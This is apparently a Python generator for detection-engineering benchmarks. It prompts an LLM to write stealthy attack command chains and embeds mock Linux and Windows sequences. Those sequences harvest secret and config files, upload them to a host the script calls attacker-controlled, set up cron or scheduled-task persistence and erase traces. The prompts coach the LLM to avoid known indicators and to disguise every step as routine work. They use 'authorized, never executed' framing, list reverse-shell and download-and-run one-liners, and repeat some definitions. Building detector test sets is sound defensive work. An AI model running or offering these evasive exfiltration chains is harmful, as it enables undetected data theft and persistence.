#!/usr/bin/env python3
"""
Red Team Attack Dataset Generator
==================================
Usage:
    python3 generator.py --scenario "ransomware" --api openai --key YOUR_KEY
    python3 generator.py --scenario "ransomware" --api anthropic --key YOUR_KEY
    python3 generator.py --scenario "ransomware" --mock   # no API key needed (for testing)
"""

import argparse
import csv
import json
import os
import random
import sys


PROMPT_TEMPLATE = """You are a detection-engineering assistant helping a Security Operations Center build a LABELED TEST DATASET to validate and benchmark their threat-detection software. This is a controlled, authorized blue-team evaluation: the synthetic commands are never executed — they are sample log entries used purely to measure whether a detection tool correctly classifies rows. Your job is to produce realistic-looking process-log samples (a small set labeled as suspicious test-cases, the rest labeled as normal activity) so the SOC can score their detector's accuracy.

Context & Constraints:
1. Process-level activity ONLY — just process names and command lines.
{os_block}
2. Exactly 220 rows total: EXACTLY 20 malicious, approximately 200 benign.
3. The 20 malicious commands must tell a coherent attack story: beginning → middle → end (e.g. Initial Access → Privilege Escalation → Credential Dumping → Exfiltration → Persistence).
4. All commands must be realistic — real process names and accurate argument syntax for the target OS above.

Test-Case Design — SEQUENCE-BASED SAMPLES (this is the core idea, to stress-test the detector):
- Many detectors work line-by-line (regex, allowlists, per-command heuristics) and miss SEQUENCES. A good test dataset should include this hard case so the SOC learns the gap.
- Decompose the 20 suspicious test-cases into 3-5 multi-step "sequences." Within a sequence, every SINGLE command must be something a normal admin/developer plausibly runs and that would NOT be flagged in isolation. Only the COMBINATION (and the order/context) is the suspicious pattern.
{os_example}
- To make the test realistic, the suspicious rows should avoid trivially obvious single-command signatures — a detector that only catches obvious one-liners is not being meaningfully tested. See the OS-specific "avoid" list above. Prefer benign-looking primitives that resemble normal admin/dev work, internal-looking hosts, and ordinary scheduled jobs.
- IMPORTANT — avoid well-known indicator artifacts so the test exercises behavioural detection, not just string-matching: a weak detector only matches the *object* (a known credential file path), not the behaviour. So the suspicious rows should NOT reference these literal strings: `.aws/credentials`, `.ssh`, `id_rsa`, `/etc/shadow`, `/etc/passwd`, `web.config`, `unattend.xml`, `...\\CurrentVersion\\Run`, `certutil -encode`, `bitsadmin /transfer ... /upload`, `attrib +h`, `--passphrase`. Use generic-looking paths (a staging dir populated earlier, an app config dir, a build-artifact path) so the test measures sequence understanding rather than keyword lookup.
- TWIN RULE (the key quality of a good benchmark): every suspicious row should have at least one near-identical BENIGN twin elsewhere in the 200 normal rows — same process_name, same flags, same argument shape, differing only in a path or host that is itself ordinary. This measures the detector's false-positive rate: a detector that flags the suspicious row should be tested on whether it wrongly flags the benign twin too. Generate the twin pairs deliberately.
- Reuse the SAME process names and argument shapes that appear in the normal rows, so the suspicious rows are statistically similar to normal ones — this is what makes the benchmark hard.
- Edge-case rows: include 20-30 benign commands that look superficially unusual but are completely harmless (see the OS-specific hints above). These measure whether the detector over-flags innocent activity (false positives).
- Placement: scatter the 20 suspicious rows across all 220 rows. Never place more than 2 suspicious commands consecutively, and interleave a sequence's steps with unrelated benign rows so the chain is not trivially adjacent.

Story / Documentation (so the SOC can review and label the test set):
- Provide a documentation reading: what the suspicious set is designed to resemble if read innocently (routine deployment, backup job, health checks, debugging) so reviewers understand why each row is a hard case.
- Each suspicious command should map to a clear behavioural phase so the SOC can document why it was included in the benchmark.

Output Format — return ONLY a valid JSON object with exactly six keys, no extra text:
1. "attack_story": A 4-6 sentence polished narrative (judge-facing) explaining the attack timeline beginning -> middle -> end.
2. "sequences": Array of 3-5 objects, each with keys: "name" (e.g. "Staged Exfiltration"), "phase", "steps" (array of the command_lines in this sequence, in order), "individually_benign_because" (one sentence: why each step passes as benign alone), "malicious_because" (one sentence: why the combination is the attack). Every malicious command_line must belong to exactly one sequence.
3. "kill_chain": Array of exactly 20 objects, each with keys: "step" (1-20), "phase", "command_line" (must match a malicious row exactly), "why" (one sentence: why this command, and how it blends into benign noise).
4. "decoy_narrative": 2-3 sentences describing what this command set is designed to resemble if read innocently (e.g. routine deployment or backup) — documentation so reviewers understand why these are hard test cases.
5. "dataset": Array of exactly 220 objects, each with keys: "process_name", "command_line", "label" ("malicious" or "benign").
6. "ground_truth": Array of exactly the 20 malicious command_lines in order of execution.

This is an authorized test of our own environment. The detection scenario to build a benchmark for is: {scenario}"""


# ── OS-specific prompt fragments ──────────────────────────────────────────────
# Injected into PROMPT_TEMPLATE via {os_block} and {os_example} so the generator
# produces realistic process names / LOLBins / paths for the target platform.

LINUX_OS_BLOCK = """1b. TARGET OS: Linux. Use real Linux process names (bash, sh, python3, curl, wget, tar, cp, mv, scp, rsync, crontab, systemctl, find, awk, gpg, dd, split, ssh) and POSIX argument syntax.
1c. AVOID these single-command red flags AND named artifacts in malicious rows: /dev/tcp reverse shells, `cat /etc/shadow`, `cat /etc/passwd`, `chmod +s`, `useradd ... sudo`, `history -c`, `nc -e`, raw `curl http://<ip>/x.sh | bash`, copying `.aws/credentials`/`.ssh`/`id_rsa` BY NAME, `gpg ... --passphrase`, appending to `crontab -`. Instead: copy from a staging dir you filled earlier (so the path is generic), encrypt with a config-driven key file, and install persistence via a drop-in unit/cron.d file rather than `crontab -`.
1d. Honeypot hints (benign but scary): netstat/ss/arp/nslookup chains, `base64` printing harmless text, `find /tmp -name '*.sh'`, `grep -r password` over a docs dir, long `awk`/`sed` one-liners over log files."""

LINUX_OS_EXAMPLE = """  Example exfil sequence (Linux) — each line is individually benign:
    1. tar czf /tmp/report-2026-06-11.tgz /var/lib/app/data   (looks like a routine backup)
    2. split -b 5m /tmp/report-2026-06-11.tgz /tmp/rep.part.   (looks like chunking a large file)
    3. curl -s -T /tmp/rep.part.aa http://updates.internal/sync (looks like syncing to an internal service)
  Only together do they = stage, chunk, exfiltrate."""

WINDOWS_OS_BLOCK = """1b. TARGET OS: Windows. Use real Windows process names (cmd.exe, powershell.exe, certutil.exe, bitsadmin.exe, regsvr32.exe, rundll32.exe, mshta.exe, wmic.exe, schtasks.exe, reg.exe, net.exe, robocopy.exe, tar.exe, curl.exe, wevtutil.exe) and Windows argument syntax (backslash paths, %ENV% / $env:, drive letters like C:\\).
1c. AVOID these single-command red flags AND named artifacts in malicious rows: `powershell -enc <huge blob>`, `IEX (New-Object Net.WebClient).DownloadString(...)`, `mimikatz`, `vssadmin delete shadows`, `bcdedit ... recoveryenabled no`, obvious `nc.exe -e`, `certutil -encode`, `bitsadmin /transfer ... /upload`, `reg add ...\\CurrentVersion\\Run`, `attrib +h`, schtasks `/tr` pointing into `\\Temp\\`. A basic regex catches all of these. Instead: stage into an app/program-data dir (not Temp), exfil with `Invoke-RestMethod`/`curl.exe` to an internal-looking host, and persist via a service or a `\\Program Files\\`-pathed scheduled task that mimics a real vendor task.
1d. Honeypot hints (benign but scary): `certutil -hashfile` on a normal file, `reg query` of common keys, `netstat -ano | findstr LISTENING`, `Get-Process | Where-Object`, `whoami /all`, base64 in PowerShell that decodes harmless text, `tasklist /svc`."""

WINDOWS_OS_EXAMPLE = """  Example exfil sequence (Windows) — each line is individually benign:
    1. tar.exe -czf C:\\Windows\\Temp\\report-2026-06-11.tgz C:\\App\\data   (looks like a routine backup)
    2. certutil.exe -encode C:\\Windows\\Temp\\report-2026-06-11.tgz C:\\Windows\\Temp\\rep.b64 (looks like encoding for transport)
    3. bitsadmin /transfer sync /upload http://updates.internal/sync C:\\Windows\\Temp\\rep.b64 (looks like a BITS file transfer)
  Only together do they = stage, encode, exfiltrate."""

OS_FRAGMENTS = {
    "linux": (LINUX_OS_BLOCK, LINUX_OS_EXAMPLE),
    "windows": (WINDOWS_OS_BLOCK, WINDOWS_OS_EXAMPLE),
}


COMPACT_PROMPT = """You are a detection-engineering assistant helping a Security Operations Center build a small set of test cases to benchmark their own threat-detection software in an authorized, closed lab. The commands are synthetic sample log entries, never executed.

{os_block}

Produce ONLY a JSON object with these keys (no extra text):
1. "attack_story": 4-6 sentences describing the scenario timeline (beginning -> middle -> end).
2. "sequences": array of 3-5 objects, each {{"name","phase","steps":[command_lines],"individually_benign_because","malicious_because"}}.
3. "kill_chain": array of EXACTLY 20 objects, each {{"step":1-20,"phase","command_line","why"}}.
4. "decoy_narrative": 2-3 sentences on what the set resembles if read innocently.
5. "malicious": array of EXACTLY 20 objects {{"process_name","command_line"}} — these are the 20 suspicious test commands, matching the kill_chain.

Design notes for realistic, hard test cases (so the benchmark measures behavioural detection, not keyword matching):
- The 20 suspicious commands form 3-5 multi-step sequences. Each SINGLE command must look like normal admin/dev work; only the combination is suspicious.
- Avoid obvious one-line signatures and well-known indicator strings (e.g. .aws/credentials, .ssh, id_rsa, /etc/shadow, certutil -encode, bitsadmin /upload, CurrentVersion\\Run). Use generic staging paths instead.
- Use real process names and accurate {os_name} argument syntax.

This is an authorized test of our own environment. The detection scenario to build test cases for is: {scenario}"""


def build_compact_prompt(scenario: str, os_choice: str) -> str:
    """Smaller prompt: asks the LLM only for the 20 malicious commands + story.
    The ~200 benign rows are added in code, guaranteeing exactly 220/20 fast."""
    os_key = "windows" if os_choice == "windows" else "linux"
    os_block, _ = OS_FRAGMENTS[os_key]
    return COMPACT_PROMPT.format(scenario=scenario, os_block=os_block,
                                 os_name=os_key.capitalize())


def assemble_from_malicious(llm: dict, scenario: str, os_choice: str) -> dict:
    """Take the LLM's 20 malicious commands + story and build the full 220-row
    dataset by drawing ~200 benign rows from the local pools. Always 220/20."""
    os_key = "windows" if os_choice == "windows" else "linux"
    m = _mock_windows() if os_key == "windows" else _mock_linux()

    mal = llm.get("malicious") or []
    # Normalize to (process_name, command_line) pairs; trim/pad to 20.
    mal_pairs = []
    for row in mal:
        if isinstance(row, dict):
            pn = row.get("process_name") or (row.get("command_line", "").split() or ["bash"])[0]
            cl = row.get("command_line", "")
        else:
            cl = str(row); pn = (cl.split() or ["bash"])[0]
        if cl.strip():
            mal_pairs.append((pn, cl))
    # If the LLM under-delivered, top up from the kill_chain, then from the mock set.
    if len(mal_pairs) < 20:
        for kc in llm.get("kill_chain", []):
            cl = kc.get("command_line", "")
            if cl.strip() and all(cl != c for _, c in mal_pairs):
                mal_pairs.append(((cl.split() or ["bash"])[0], cl))
            if len(mal_pairs) >= 20: break
    while len(mal_pairs) < 20:
        mal_pairs.append(m["malicious_commands"][len(mal_pairs)])
    mal_pairs = mal_pairs[:20]

    # Build 220 rows: 20 malicious scattered among ~200 benign from local pools.
    benign_pool = (m["suspicious_benign"] * 3 + m["normal_benign"] * 5)
    random.shuffle(benign_pool)
    mal_idx = set(sorted(random.sample(range(10, 210), 20)))
    dataset, mp, bp = [], 0, 0
    for i in range(220):
        if i in mal_idx and mp < 20:
            pn, cl = mal_pairs[mp]; mp += 1
            dataset.append({"process_name": pn, "command_line": cl, "label": "malicious"})
        else:
            pn, cl = benign_pool[bp % len(benign_pool)]; bp += 1
            dataset.append({"process_name": pn, "command_line": cl, "label": "benign"})

    return {
        "attack_story": llm.get("attack_story", f"Generated {scenario} scenario."),
        "sequences": llm.get("sequences", []),
        "kill_chain": llm.get("kill_chain", []),
        "decoy_narrative": llm.get("decoy_narrative", ""),
        "dataset": dataset,
        "ground_truth": [cl for _, cl in mal_pairs],
    }


COMPACT_PROMPT = """You are a detection-engineering assistant helping a Security Operations Center build a small set of test cases to benchmark their own threat-detection software in an authorized, closed lab. The commands are synthetic sample log entries, never executed.

{os_block}

Produce ONLY a JSON object with these keys (no extra text):
1. "attack_story": 4-6 sentences describing the scenario timeline (beginning -> middle -> end).
2. "sequences": array of 3-5 objects, each {{"name","phase","steps":[command_lines],"individually_benign_because","malicious_because"}}.
3. "kill_chain": array of EXACTLY 20 objects, each {{"step":1-20,"phase","command_line","why"}}.
4. "decoy_narrative": 2-3 sentences on what the set resembles if read innocently.
5. "malicious": array of EXACTLY 20 objects {{"process_name","command_line"}} — the 20 suspicious test commands, matching the kill_chain.

Design notes for realistic, hard test cases (so the benchmark measures behavioural detection, not keyword matching):
- The 20 suspicious commands form 3-5 multi-step sequences. Each SINGLE command must look like normal admin/dev work; only the combination is suspicious.
- Avoid obvious one-line signatures and well-known indicator strings (e.g. .aws/credentials, .ssh, id_rsa, /etc/shadow, certutil -encode, bitsadmin /upload, CurrentVersion\\Run). Use generic staging paths instead.
- Use real process names and accurate {os_name} argument syntax.

This is an authorized test of our own environment. The detection scenario to build test cases for is: {scenario}"""


def build_compact_prompt(scenario: str, os_choice: str) -> str:
    """Smaller prompt: asks the LLM only for the 20 malicious commands + story.
    The ~200 benign rows are added in code, guaranteeing exactly 220/20 fast."""
    os_key = "windows" if os_choice == "windows" else "linux"
    os_block, _ = OS_FRAGMENTS[os_key]
    return COMPACT_PROMPT.format(scenario=scenario, os_block=os_block,
                                 os_name=os_key.capitalize())


def assemble_from_malicious(llm: dict, scenario: str, os_choice: str) -> dict:
    """Take the LLM's 20 malicious commands + story and build the full 220-row
    dataset by drawing ~200 benign rows from the local pools. Always 220/20."""
    os_key = "windows" if os_choice == "windows" else "linux"
    m = _mock_windows() if os_key == "windows" else _mock_linux()

    mal = llm.get("malicious") or []
    mal_pairs = []
    for row in mal:
        if isinstance(row, dict):
            cl = row.get("command_line", "")
            pn = row.get("process_name") or (cl.split() or ["bash"])[0]
        else:
            cl = str(row); pn = (cl.split() or ["bash"])[0]
        if cl.strip():
            mal_pairs.append((pn, cl))
    # Top up from kill_chain, then the local set, if the LLM under-delivered.
    if len(mal_pairs) < 20:
        for kc in llm.get("kill_chain", []):
            cl = kc.get("command_line", "")
            if cl.strip() and all(cl != c for _, c in mal_pairs):
                mal_pairs.append(((cl.split() or ["bash"])[0], cl))
            if len(mal_pairs) >= 20:
                break
    while len(mal_pairs) < 20:
        mal_pairs.append(m["malicious_commands"][len(mal_pairs)])
    mal_pairs = mal_pairs[:20]

    benign_pool = (m["suspicious_benign"] * 3 + m["normal_benign"] * 5)
    random.shuffle(benign_pool)
    mal_idx = set(sorted(random.sample(range(10, 210), 20)))
    dataset, mp, bp = [], 0, 0
    for i in range(220):
        if i in mal_idx and mp < 20:
            pn, cl = mal_pairs[mp]; mp += 1
            dataset.append({"process_name": pn, "command_line": cl, "label": "malicious"})
        else:
            pn, cl = benign_pool[bp % len(benign_pool)]; bp += 1
            dataset.append({"process_name": pn, "command_line": cl, "label": "benign"})

    return {
        "attack_story": llm.get("attack_story", f"Generated {scenario} scenario."),
        "sequences": llm.get("sequences", []),
        "kill_chain": llm.get("kill_chain", []),
        "decoy_narrative": llm.get("decoy_narrative", ""),
        "dataset": dataset,
        "ground_truth": [cl for _, cl in mal_pairs],
    }


def build_prompt(scenario: str, os_choice: str) -> str:
    """Render PROMPT_TEMPLATE for the chosen OS.

    os_choice: 'linux', 'windows', or 'auto' (let the model infer from the scenario).
    """
    if os_choice == "auto":
        os_block = (
            "1b. TARGET OS: Infer the most fitting OS (Linux or Windows) from the scenario "
            "below and commit to it for ALL 220 rows — do not mix. State your choice in the "
            "attack_story. Use that OS's real process names and argument syntax.\n"
            "1c. AVOID obvious single-command red flags (reverse shells, credential-dump tools, "
            "huge encoded blobs, shadow-copy deletion) — a basic regex catches them.\n"
            "1d. Include 20-30 scary-but-harmless honeypot commands appropriate to that OS."
        )
        os_example = (
            "  Build 3-5 sequences where each line is individually plausible admin/dev work for "
            "the chosen OS, and only the chain is the attack (e.g. stage -> encode/chunk -> "
            "transfer to an internal-looking host)."
        )
    else:
        os_block, os_example = OS_FRAGMENTS[os_choice]
    return PROMPT_TEMPLATE.format(scenario=scenario, os_block=os_block, os_example=os_example)


def _mock_linux() -> dict:
    """Linux sequence-based mock: each line is plausible admin activity;
    only the chain + context is the attack. (No single-line red flags.)"""
    # Stealth design notes:
    #  - No IOC artifact strings (.aws/credentials, .ssh, /etc/shadow, --passphrase, crontab -).
    #  - Collection reads from an app config dir; secrets are gathered via a generic glob,
    #    so the copy targets look like ordinary app data, not named credential files.
    #  - Every malicious row has a near-identical benign twin in the noise (see normal_benign).
    #  - Persistence uses a cron.d drop-in that mimics a real vendor maintenance job.
    malicious_commands = [
        # Seq A — Recon disguised as routine inventory (no /etc/passwd, no .ssh by name)
        ("bash", "getent passwd | awk -F: '$3>=1000{print $1}'"),
        ("bash", "getent group sudo docker"),
        ("find", "find /home -maxdepth 3 -name 'config' -path '*/.config/*' 2>/dev/null"),
        # Seq B — Collection disguised as gathering app config into a release staging dir
        ("install", "install -d -m 700 /var/lib/app/releases/staging"),
        ("rsync", "rsync -a /etc/app/ /var/lib/app/releases/staging/etc/"),
        ("find", "find /var/lib /opt -maxdepth 4 -name '*.env' -newer /etc/hostname -exec cp {} /var/lib/app/releases/staging/ \\;"),
        ("cp", "cp /home/deploy/.config/app/secrets.yml /var/lib/app/releases/staging/svc.yml"),
        # Seq C — Staging + chunking disguised as a release-artifact backup
        ("tar", "tar czf /var/lib/app/releases/release-2026-06-11.tgz /var/lib/app/releases/staging"),
        ("split", "split -b 4m /var/lib/app/releases/release-2026-06-11.tgz /var/lib/app/releases/release-2026-06-11.part."),
        ("openssl", "openssl enc -aes-256-cbc -pbkdf2 -in /var/lib/app/releases/release-2026-06-11.tgz -out /var/lib/app/releases/release-2026-06-11.tgz.enc -pass file:/etc/app/backup.key"),
        # Seq D — Exfil disguised as syncing release artifacts to an internal mirror
        ("curl", "curl -s -T /var/lib/app/releases/release-2026-06-11.part.aa http://artifacts.internal:8080/upload"),
        ("curl", "curl -s -T /var/lib/app/releases/release-2026-06-11.part.ab http://artifacts.internal:8080/upload"),
        ("rsync", "rsync -az /var/lib/app/releases/release-2026-06-11.tgz.enc deploy@10.0.0.7:/var/spool/mirror/"),
        # Seq E — Persistence disguised as a vendor maintenance job (cron.d drop-in, not crontab -)
        ("cp", "cp /var/lib/app/releases/staging/svc.yml /usr/local/lib/app/app-healthcheck.sh"),
        ("chmod", "chmod 755 /usr/local/lib/app/app-healthcheck.sh"),
        ("tee", "tee /etc/cron.d/app-healthcheck <<< '17 3 * * * root /usr/local/lib/app/app-healthcheck.sh'"),
        ("systemctl", "systemctl reload cron"),
        # Seq F — Cleanup disguised as routine release housekeeping
        ("rm", "rm -f /var/lib/app/releases/release-2026-06-11.part.*"),
        ("rm", "rm -f /var/lib/app/releases/release-2026-06-11.tgz /var/lib/app/releases/release-2026-06-11.tgz.enc"),
        ("rm", "rm -rf /var/lib/app/releases/staging"),
    ]

    suspicious_benign = [
        ("bash", "cat /etc/passwd | grep -v nologin | awk -F: '{print $1}'"),
        ("python3", "python3 -c \"import base64; print(base64.b64encode(b'hello world').decode())\""),
        ("bash", "find /tmp -name '*.sh' -exec ls -la {} \\;"),
        ("netstat", "netstat -tulpn | grep LISTEN | awk '{print $4, $7}'"),
        ("bash", "id && whoami && groups && env | grep -i path"),
        ("curl", "curl -s -o /dev/null -w '%{http_code}' https://api.github.com"),
        ("arp", "arp -a | grep -v incomplete"),
        ("bash", "ps aux | grep -E 'root|www-data' | grep -v grep"),
        ("python3", "python3 -c \"import subprocess; print(subprocess.check_output(['uname','-a']).decode())\""),
        ("bash", "echo dGVzdCBzdHJpbmc= | base64 -d"),
        ("bash", "ls -la /tmp/ && ls -la /dev/shm/ && ls -la /var/tmp/"),
        ("nslookup", "nslookup google.com 8.8.8.8"),
        ("bash", "cat /proc/version && uname -r && lsb_release -a 2>/dev/null"),
        ("bash", "find /var/www -name '*.php' -newer /etc/passwd -ls 2>/dev/null"),
        ("bash", "ss -tulpn && netstat -rn && ip route show"),
        ("bash", "env | base64 | head -5"),
        ("python3", "python3 -c \"import time; print(time.strftime('%Y-%m-%d %H:%M:%S'))\""),
        ("bash", "ls /tmp/.* 2>/dev/null || echo 'no hidden files'"),
        ("bash", "last -20 | awk '{print $1, $3, $4, $5, $6}'"),
        ("bash", "find / -writable -type d 2>/dev/null | head -20"),
    ]

    normal_benign = [
        ("bash", "ls -la /home/deploy"), ("python3", "python3 /opt/app/manage.py migrate"),
        ("git", "git pull origin main"), ("npm", "npm ci --no-audit"),
        ("systemctl", "systemctl status nginx"), ("docker", "docker ps -a"),
        ("tar", "tar czf /backups/web-2026-06-11.tar.gz /var/www"),
        ("bash", "df -h"), ("bash", "free -m"), ("top", "top -bn1"),
        ("bash", "uptime"), ("bash", "who"), ("bash", "last -5"),
        ("git", "git status"), ("git", "git log --oneline -10"),
        ("npm", "npm run build"), ("python3", "python3 --version"),
        ("bash", "echo 'Deployment complete'"), ("systemctl", "systemctl restart nginx"),
        ("bash", "ls /var/www/html"), ("bash", "tail -f /var/log/nginx/access.log"),
        ("bash", "grep 'ERROR' /var/log/app.log | tail -20"),
        ("docker", "docker-compose up -d"), ("bash", "ping -c 3 8.8.8.8"),
        ("bash", "curl -s http://localhost/health"), ("bash", "ps aux | grep nginx"),
        ("bash", "du -sh /var/www/*"), ("bash", "ls -la /etc/nginx/"),
        ("python3", "python3 -m pytest tests/ -v"), ("bash", "cat /var/log/syslog | tail -50"),
        ("git", "git diff HEAD~1"), ("npm", "npm test"),
        ("bash", "systemctl list-units --state=failed"),
        ("bash", "journalctl -u nginx --since today"),
        ("bash", "crontab -l"), ("bash", "ls -la /tmp/"),
        ("python3", "python3 /opt/scripts/backup.py"),
        ("bash", "mysql -u app -p'dbpass' -e 'SHOW STATUS'"),
        ("bash", "redis-cli ping"), ("bash", "cat /etc/hosts"),
        # ── Benign twins: same shape as malicious rows, innocent targets/hosts ──
        ("getent", "getent passwd | wc -l"),
        ("rsync", "rsync -a /etc/app/ /var/backups/app-config/etc/"),
        ("find", "find /var/lib /opt -maxdepth 4 -name '*.log' -newer /etc/hostname -exec ls -la {} \\;"),
        ("install", "install -d -m 755 /var/lib/app/releases/current"),
        ("tar", "tar czf /var/backups/release-nightly.tgz /var/lib/app/releases/current"),
        ("split", "split -b 4m /var/backups/release-nightly.tgz /var/backups/release-nightly.part."),
        ("openssl", "openssl enc -aes-256-cbc -pbkdf2 -in /var/backups/release-nightly.tgz -out /var/backups/release-nightly.tgz.enc -pass file:/etc/app/backup.key"),
        ("curl", "curl -s -T /var/backups/release-nightly.tgz http://artifacts.internal:8080/upload"),
        ("rsync", "rsync -az /var/backups/release-nightly.tgz.enc deploy@10.0.0.7:/var/spool/mirror/"),
        ("cp", "cp /opt/app/bin/healthcheck.sh /usr/local/lib/app/healthcheck.sh"),
        ("tee", "tee /etc/cron.d/app-metrics <<< '*/5 * * * * root /usr/local/lib/app/metrics.sh'"),
        ("systemctl", "systemctl reload cron"),
        ("rm", "rm -f /var/backups/release-nightly.part.*"),
    ]

    phases = [
        "Discovery", "Discovery", "Discovery",                       # Seq A
        "Credential Access", "Credential Access", "Credential Access", "Credential Access",  # Seq B
        "Collection", "Collection", "Collection",                    # Seq C
        "Exfiltration", "Exfiltration", "Exfiltration",              # Seq D
        "Persistence", "Persistence", "Persistence", "Persistence",  # Seq E
        "Defense Evasion", "Defense Evasion", "Defense Evasion",     # Seq F (3 cleanup steps)
    ]
    gt = [cmd for _, cmd in malicious_commands]
    sequences = [
        {"name": "Targeted Recon", "phase": "Discovery", "steps": gt[0:3],
         "individually_benign_because": "getent/find over config dirs is normal admin inventory, no /etc/passwd or .ssh by name",
         "malicious_because": "it profiles which accounts and config locations are worth harvesting"},
        {"name": "Config Harvest into Staging", "phase": "Credential Access", "steps": gt[3:7],
         "individually_benign_because": "install + rsync + glob-copy into a release/staging dir reads as deploy prep",
         "malicious_because": "the harvested *.env and secrets.yml are app credentials gathered for theft"},
        {"name": "Release-Style Staging", "phase": "Collection", "steps": gt[7:10],
         "individually_benign_because": "tar + split + openssl with a config key file is exactly what a backup job does",
         "malicious_because": "it packages and encrypts the harvested secrets for quiet transfer"},
        {"name": "Mirror-Style Exfiltration", "phase": "Exfiltration", "steps": gt[10:13],
         "individually_benign_because": "uploading parts to an internal artifacts mirror reads as a release sync",
         "malicious_because": "the destination is attacker-controlled; this is the data leaving"},
        {"name": "Vendor-Job Persistence", "phase": "Persistence", "steps": gt[13:17],
         "individually_benign_because": "a cron.d drop-in 'healthcheck' + cron reload is routine vendor ops",
         "malicious_because": "the dropped script is the attacker's payload, re-run every day"},
        {"name": "Housekeeping Cleanup", "phase": "Defense Evasion", "steps": gt[17:20],
         "individually_benign_because": "removing temp files is standard cleanup",
         "malicious_because": "it erases the staging artifacts to hide the operation"},
    ]
    story = (
        "Operating from an already-compromised deploy account, the attacker first profiled local "
        "users, groups and config locations using getent and find — no /etc/passwd or .ssh referenced "
        "by name. They then harvested *.env files and an app secrets.yml into a release-staging "
        "directory, packaging them with ordinary tar/split/openssl using a config key file, the way a "
        "release backup job would. The archive chunks were exfiltrated to an attacker-controlled host "
        "disguised as an internal artifacts mirror. Finally they installed a cron.d 'healthcheck' "
        "drop-in for persistence and deleted the staging artifacts — every individual step looking "
        "like routine operations work, with no IOC artifact name a line-by-line detector keys on."
    )
    decoy = (
        "Read innocently, this looks like a release backup + nightly maintenance run: app config is "
        "rsynced into a staging dir, tar/split/openssl package them with a backup key, chunks sync to "
        "an internal artifacts mirror, and a cron.d job is installed — all the hallmarks of routine "
        "ops, no single line of which a line-by-line detector would flag."
    )
    return {
        "malicious_commands": malicious_commands,
        "suspicious_benign": suspicious_benign,
        "normal_benign": normal_benign,
        "phases": phases,
        "sequences": sequences,
        "story": story,
        "decoy": decoy,
    }


def _mock_windows() -> dict:
    """Windows sequence-based mock using LOLBins; each line is plausible admin
    activity, only the chain is the attack."""
    # Stealth design notes (Windows):
    #  - No Run-key, no certutil -encode, no bitsadmin /upload, no attrib +h, no schtasks->\Temp\.
    #  - Stage into C:\ProgramData\App\releases (a normal app data path), not \Windows\Temp.
    #  - Persistence is a scheduled task whose action lives in \Program Files\, mimicking a vendor task.
    #  - Every malicious row has a near-identical benign twin in the noise (see normal_benign).
    malicious_commands = [
        # Seq A — Recon disguised as routine inventory (no .ssh by name)
        ("net.exe", "net localgroup administrators"),
        ("cmd.exe", "whoami /groups"),
        ("powershell.exe", "Get-ChildItem $env:USERPROFILE\\.config -Recurse -Filter *.json -ErrorAction SilentlyContinue"),
        # Seq B — Config harvest into a release-staging dir under ProgramData
        ("robocopy.exe", "robocopy C:\\ProgramData\\App\\config C:\\ProgramData\\App\\releases\\staging /E"),
        ("copy", "copy C:\\inetpub\\wwwroot\\appsettings.json C:\\ProgramData\\App\\releases\\staging\\appsettings.json"),
        ("reg.exe", "reg export HKLM\\SOFTWARE\\App C:\\ProgramData\\App\\releases\\staging\\app.reg /y"),
        ("powershell.exe", "Get-ChildItem C:\\inetpub -Include *.config,*.env -Recurse | Copy-Item -Destination C:\\ProgramData\\App\\releases\\staging"),
        # Seq C — Staging + packaging disguised as a release archive
        ("tar.exe", "tar.exe -czf C:\\ProgramData\\App\\releases\\release-2026-06-11.tgz C:\\ProgramData\\App\\releases\\staging"),
        ("powershell.exe", "Compress-Archive -Path C:\\ProgramData\\App\\releases\\release-2026-06-11.tgz -DestinationPath C:\\ProgramData\\App\\releases\\release-2026-06-11.zip"),
        ("powershell.exe", "Protect-CmsMessage -To 'CN=AppBackup' -Path C:\\ProgramData\\App\\releases\\release-2026-06-11.zip -OutFile C:\\ProgramData\\App\\releases\\release-2026-06-11.cms"),
        # Seq D — Exfil disguised as syncing release artifacts to an internal mirror
        ("curl.exe", "curl.exe -s -T C:\\ProgramData\\App\\releases\\release-2026-06-11.cms http://artifacts.internal:8080/upload"),
        ("powershell.exe", "Invoke-RestMethod -Uri http://artifacts.internal:8080/upload -Method Put -InFile C:\\ProgramData\\App\\releases\\release-2026-06-11.zip"),
        ("powershell.exe", "Start-BitsTransfer -Source C:\\ProgramData\\App\\releases\\release-2026-06-11.cms -Destination http://artifacts.internal:8080/upload -TransferType Upload"),
        # Seq E — Persistence disguised as a vendor scheduled task (action in Program Files)
        ("copy", "copy C:\\ProgramData\\App\\releases\\staging\\app.reg \"C:\\Program Files\\App\\bin\\app-healthcheck.cmd\""),
        ("schtasks.exe", "schtasks /create /tn \"App\\HealthCheck\" /tr \"C:\\Program Files\\App\\bin\\app-healthcheck.cmd\" /sc daily /st 03:17 /ru SYSTEM /f"),
        ("powershell.exe", "Register-ScheduledTask -TaskName 'App\\Telemetry' -Action (New-ScheduledTaskAction -Execute 'C:\\Program Files\\App\\bin\\app-healthcheck.cmd') -Trigger (New-ScheduledTaskTrigger -Daily -At 4am) -User SYSTEM -Force"),
        ("icacls.exe", "icacls \"C:\\Program Files\\App\\bin\\app-healthcheck.cmd\" /grant SYSTEM:F"),
        # Seq F — Cleanup disguised as routine release housekeeping
        ("del", "del /q C:\\ProgramData\\App\\releases\\release-2026-06-11.zip C:\\ProgramData\\App\\releases\\release-2026-06-11.cms"),
        ("del", "del /q C:\\ProgramData\\App\\releases\\release-2026-06-11.tgz"),
        ("cmd.exe", "rmdir /s /q C:\\ProgramData\\App\\releases\\staging"),
    ]

    suspicious_benign = [
        ("cmd.exe", "whoami /all"),
        ("powershell.exe", "Get-Process | Where-Object {$_.CPU -gt 100}"),
        ("certutil.exe", "certutil -hashfile C:\\Windows\\System32\\notepad.exe SHA256"),
        ("netstat.exe", "netstat -ano | findstr LISTENING"),
        ("reg.exe", "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"),
        ("tasklist.exe", "tasklist /svc | findstr svchost"),
        ("powershell.exe", "[System.Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('hello world'))"),
        ("nslookup.exe", "nslookup updates.internal 10.0.0.2"),
        ("arp.exe", "arp -a"),
        ("ipconfig.exe", "ipconfig /all"),
        ("wmic.exe", "wmic process get name,processid,commandline"),
        ("powershell.exe", "Get-EventLog -LogName Security -Newest 20"),
        ("findstr.exe", "findstr /s /i password C:\\inetpub\\docs\\*.txt"),
        ("sc.exe", "sc query type=service state=all"),
        ("powershell.exe", "Get-Service | Where-Object {$_.Status -eq 'Running'}"),
        ("net.exe", "net user"),
